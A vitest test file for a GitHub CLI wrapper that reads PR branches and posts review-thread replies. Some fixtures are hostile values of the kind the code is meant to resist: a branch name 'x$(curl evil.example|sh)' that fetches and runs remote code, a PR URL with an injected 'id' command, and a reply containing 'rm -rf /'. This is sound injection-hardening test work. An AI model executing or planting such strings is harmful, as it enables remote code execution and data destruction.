import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { type FakeCli, installFakeCli } from "./fakeCli.testutil.js";
import { fetchUnresolvedThreads, getPrBranch, replyToThread } from "./ghComments.js";

const PR_URL = "https://github.com/octo-org/octo-repo/pull/7";

describe("ghComments (fake gh on PATH)", () => {
  let fake: FakeCli;

  afterEach(() => fake.restore());

  describe("getPrBranch", () => {
    it("returns a normal head branch", () => {
      fake = installFakeCli({ gh: { "pr view": "feature/login" } });
      expect(getPrBranch(PR_URL)).toBe("feature/login");
      expect(fake.calls()[0].argv).toEqual([
        "gh",
        "pr",
        "view",
        PR_URL,
        "--json",
        "headRefName",
        "-q",
        ".headRefName",
      ]);
    });

    it("refuses a hostile head branch chosen by a PR author", () => {
      fake = installFakeCli({ gh: { "pr view": "x$(curl evil.example|sh)" } });
      expect(() => getPrBranch(PR_URL)).toThrow(/unsupported PR head branch name/);
    });

    it("rejects malformed PR URLs without calling gh", () => {
      fake = installFakeCli({ gh: {} });
      expect(() => getPrBranch('https://github.com/o/r"; id; "/pull/1')).toThrow(
        /Cannot parse GitHub PR URL/,
      );
      expect(fake.calls()).toHaveLength(0);
    });
  });

  describe("GraphQL calls", () => {
    beforeEach(() => {
      fake = installFakeCli({
        gh: {
          "api graphql": JSON.stringify({
            data: {
              repository: {
                pullRequest: {
                  reviewThreads: {
                    nodes: [
                      {
                        id: "T1",
                        isResolved: false,
                        path: "a.ts",
                        line: 3,
                        startLine: null,
                        comments: {
                          nodes: [
                            { id: "C1", body: "fix", author: { login: "bob" }, diffHunk: "" },
                          ],
                        },
                      },
                    ],
                  },
                },
              },
            },
          }),
        },
      });
    });

    it("sends owner/repo/number as variables in a JSON body on stdin", () => {
      const threads = fetchUnresolvedThreads(PR_URL);
      expect(threads).toHaveLength(1);

      const [call] = fake.calls();
      expect(call.argv).toEqual(["gh", "api", "graphql", "--input", "-"]);
      const body = JSON.parse(call.stdin);
      expect(body.variables).toEqual({ owner: "octo-org", repo: "octo-repo", number: 7 });
      expect(body.query).not.toContain("octo-org");
    });

    it("replies with the body as a variable, quotes and backticks intact", () => {
      const reply = "Done: `rm -rf /` won't run; it's \"quoted\" and $(literal)";
      replyToThread(PR_URL, fetchUnresolvedThreads(PR_URL)[0], reply);

      const call = fake.calls().at(-1);
      const body = JSON.parse(call?.stdin ?? "{}");
      expect(body.variables).toEqual({ threadId: "T1", body: reply });
      expect(body.query).not.toContain("rm -rf");
    });
  });
});
